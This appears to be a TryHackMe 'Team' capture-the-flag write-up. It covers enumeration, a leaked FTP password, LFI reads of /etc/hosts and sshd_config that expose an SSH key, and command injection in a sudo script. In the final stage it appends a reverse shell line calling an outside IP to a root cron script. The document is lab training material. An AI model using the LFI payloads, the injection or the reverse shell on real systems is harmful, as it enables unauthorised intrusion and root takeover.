# TryHackMe — Team

> **FTP Credential Leak | SSH Key Hidden in Config File | Local File Inclusion | Sudo Script Command Injection | Writable Root Cron Backup Script**

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)


> A "team collaboration gone wrong" box. A sloppily renamed backup script leaks FTP credentials, an internal memo reveals a private SSH key was hidden inside `sshd_config` as commented-out text, and a sudo-permitted maintenance script takes unsanitized input straight into a shell. A writable backup script finishes the job once picked up by a root cron job.

---

## 🗺️ Attack Path Summary

```
Nmap scan (21, 22, 80)
        │
        ▼
robots.txt → username "dale"
        │
        ▼
/scripts/script.txt (redacted template) → hints at an old, unredacted version
        │
        ▼
/scripts/script.old → FTP credentials: ftpuser : T3@m$h@r3
        │
        ▼
FTP → workshare/New_site.txt → mentions ".dev" vhost + id_rsa "in the config file"
        │
        ▼
dev.team.thm/script.php?page= → LFI confirmed
        │
        ▼
LFI reads /etc/ssh/sshd_config → Dale's private key hidden as comments
        │
        ▼
ssh -i id_rsa dale@team.thm → USER FLAG
        │
        ▼
sudo -l → admin_checks runnable as gyles
        │
        ▼
Command injection in admin_checks ("date" prompt) → shell as gyles
        │
        ▼
/opt/admin_stuff/script.sh → root cron runs main_backup.sh + dev_backup.sh
        │
        ▼
main_backup.sh writable by gyles → append reverse shell payload
        │
        ▼
Root cron re-runs the script → ROOT FLAG
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.48.142.163
```

<img width="763" height="325" alt="1" src="https://github.com/user-attachments/assets/e671a0bb-dfd4-4b97-8755-0884ccbf3ece" />

**Results:**

|  Port  | Service |                    Version                     |
|--------|---------|------------------------------------------------|
| 21/tcp |   ftp   |                  vsftpd 3.0.5                  |
| 22/tcp |   ssh   |           OpenSSH 8.2p1 Ubuntu 4ubuntu0.13     |
| 80/tcp |   http  | Apache httpd 2.4.41 (Ubuntu) — title: *"Team"* |

---

## 2. Web Enumeration

```bash
gobuster dir -u http://team.thm -w /usr/share/wordlists/dirb/common.txt -e php
```

<img width="779" height="484" alt="2" src="https://github.com/user-attachments/assets/dfcfdcdc-5665-40d1-b8e6-c751a32d738c" />

Standard directories plus a suspiciously tiny `robots.txt` (5 bytes).

### `robots.txt`

```
http://team.thm/robots.txt
```

<img width="650" height="168" alt="3" src="https://github.com/user-attachments/assets/a32e1994-35e7-4723-b94a-2580c716a49a" />

A likely username, noted for later.

### Digging into `/scripts/`

```bash
dirb http://team.thm/scripts -w /usr/share/wordlists/dirb/common.txt -X ".txt",".js"
```

<img width="789" height="352" alt="4" src="https://github.com/user-attachments/assets/45bd4691-ecc8-4b74-b719-33ad28a96349" />

```
http://team.thm/scripts/script.txt
```

---

## 3. Finding Leaked FTP Credentials

### `script.txt` — a redacted template

<img width="739" height="453" alt="5" src="https://github.com/user-attachments/assets/bbb1aaf1-1aaf-47c8-9590-44f02b5269aa" />

The developer's own comment gives it away — an **older version of this script, with real credentials, is still sitting on the server** under a different extension.

### Finding the old version

```bash
dirb http://team.thm/scripts check.txt -X ".txt",".js",".php",".ascii",".old"
```

<img width="729" height="416" alt="5-2" src="https://github.com/user-attachments/assets/35a9b56d-82e4-4465-a196-7845b69ba79b" />

```bash
cat script.old
```

<img width="521" height="328" alt="6" src="https://github.com/user-attachments/assets/be8d2e39-8378-4c24-973e-89289deee365" />

🔑 **Credentials found:** `ftpuser : T3@m$h@r3`

---

## 4. FTP Access

```bash
ftp team.thm
```

<img width="700" height="670" alt="7" src="https://github.com/user-attachments/assets/a4cf9355-4103-41f8-bc01-4e5edd76a1ed" />

```
230 Login successful.
ftp> cd workshare
ftp> get New_site.txt
```

### Reading the retrieved note

```bash
cat New_site.txt
```

<img width="942" height="185" alt="8-1" src="https://github.com/user-attachments/assets/bbd841fa-da4d-458d-a639-162d448f280f" />

Two leads: a hidden **`.dev`** virtual host, and a private SSH key supposedly hidden inside **"the relevant config file."**

---

## 5. Discovering the Dev Site and an LFI

<img width="451" height="157" alt="8-2" src="https://github.com/user-attachments/assets/bd38597a-13c2-43e7-b33a-dd6bae598647" />

```
http://dev.team.thm/script.php?page=teamshare.php
```

<img width="715" height="111" alt="8-3" src="https://github.com/user-attachments/assets/c9c10172-270b-40f1-a9f1-aa34c3179972" />

The `page` parameter is a strong LFI candidate.

### Confirming the LFI

```
http://dev.team.thm/script.php?page=/etc/hosts
```

<img width="918" height="177" alt="8-4" src="https://github.com/user-attachments/assets/e2ba9b5e-a63b-4da3-bb5b-3b7d0b9c819e" />

---

## 6. Finding the Hidden SSH Key

Following the memo's hint about "the relevant config file" — `sshd_config` is exactly the kind of file an SSH-related key might be stashed in:

```
http://dev.team.thm/script.php?page=/etc/ssh/sshd_config
```

<img width="728" height="941" alt="8-5" src="https://github.com/user-attachments/assets/5f551d95-09dc-43c2-b18d-dce1d9e0dc8f" />

Dale's private SSH key had been pasted into the server's `sshd_config` as comments — readable through the LFI, and trivially reconstructed by stripping the leading `#` from every line.

---

## 7. SSH Access as `dale`

<img width="680" height="348" alt="8" src="https://github.com/user-attachments/assets/aec695eb-8514-4f06-b863-9f8a6bcb88d0" />

---

## 8. Capturing the User Flag

<img width="650" height="408" alt="9" src="https://github.com/user-attachments/assets/e8bbaa78-fb2e-4c43-af11-67f01213ea76" />

🚩 **User flag:** `THM{6Y0TXHz7c2d}`

---

## 9. Privilege Escalation — `sudo` Script Command Injection

```bash
sudo -l
```

<img width="795" height="677" alt="10" src="https://github.com/user-attachments/assets/91ddff7c-13db-4196-8839-67a9c8ec0526" />

```
User dale may run the following commands on ip-10-48-185-232:
    (gyles) NOPASSWD: /home/gyles/admin_checks
```

### Reading the script

```bash
cat /home/gyles/admin_checks
```

```bash
#!/bin/bash
...
read -p "Enter name of person backing up the data: " name
echo $name >> /var/stats/stats.txt
read -p "Enter 'date' to timestamp the file: " error
printf "The Date is "
$error 2>/dev/null
...
```

The script **executes whatever the user types** at the second prompt directly as a command (`$error`), rather than passing it safely to `date`. Entering anything other than the literal word `date` results in arbitrary command execution as `gyles`.

### Exploiting it

```bash
sudo -u gyles ./admin_checks
```

```
Enter name of person backing up the data:
Enter 'date' to timestamp the file: bash
```

<img width="733" height="141" alt="11" src="https://github.com/user-attachments/assets/c4da2785-1f6f-4468-a2ff-f3e359133d70" />

Shell obtained as `gyles`, who additionally belongs to `lxd`, `editors`, and `admin` — several potential further escalation paths.

---

## 10. Finding a Writable Root Cron Script

```bash
cd /opt/admin_stuff
cat script.sh
```

<img width="533" height="293" alt="12" src="https://github.com/user-attachments/assets/1a9ab70e-e2b9-4792-aa9e-399dc78e6a2f" />

### Checking and modifying one of the referenced scripts

`main_backup.sh` turned out to be writable by `gyles` (likely via the `admin` group). A reverse shell payload was appended to its legitimate backup command:

```bash
#!/bin/bash
cp -r /var/www/team.thm/* /var/backups/www/team.thm/

bash -i >& /dev/tcp/192.168.137.77/4444 0>&1
```

<img width="712" height="281" alt="13-1" src="https://github.com/user-attachments/assets/39e5c32b-28c0-4262-8fcf-d24435648346" />

### Catching the root shell

```bash
nc -lnvp 4444
```

<img width="710" height="173" alt="13-2" src="https://github.com/user-attachments/assets/3c16bb31-2c94-42a2-9a68-7dbfb7c2172a" />

Root access achieved — without even needing the `lxd` group membership.

---

## 11. Capturing the Root Flag

<img width="371" height="68" alt="14" src="https://github.com/user-attachments/assets/fd02433a-ea0f-4279-9eb3-3059f7206015" />

🚩 **Root flag:** `THM{fhqbznavfonq}`

---

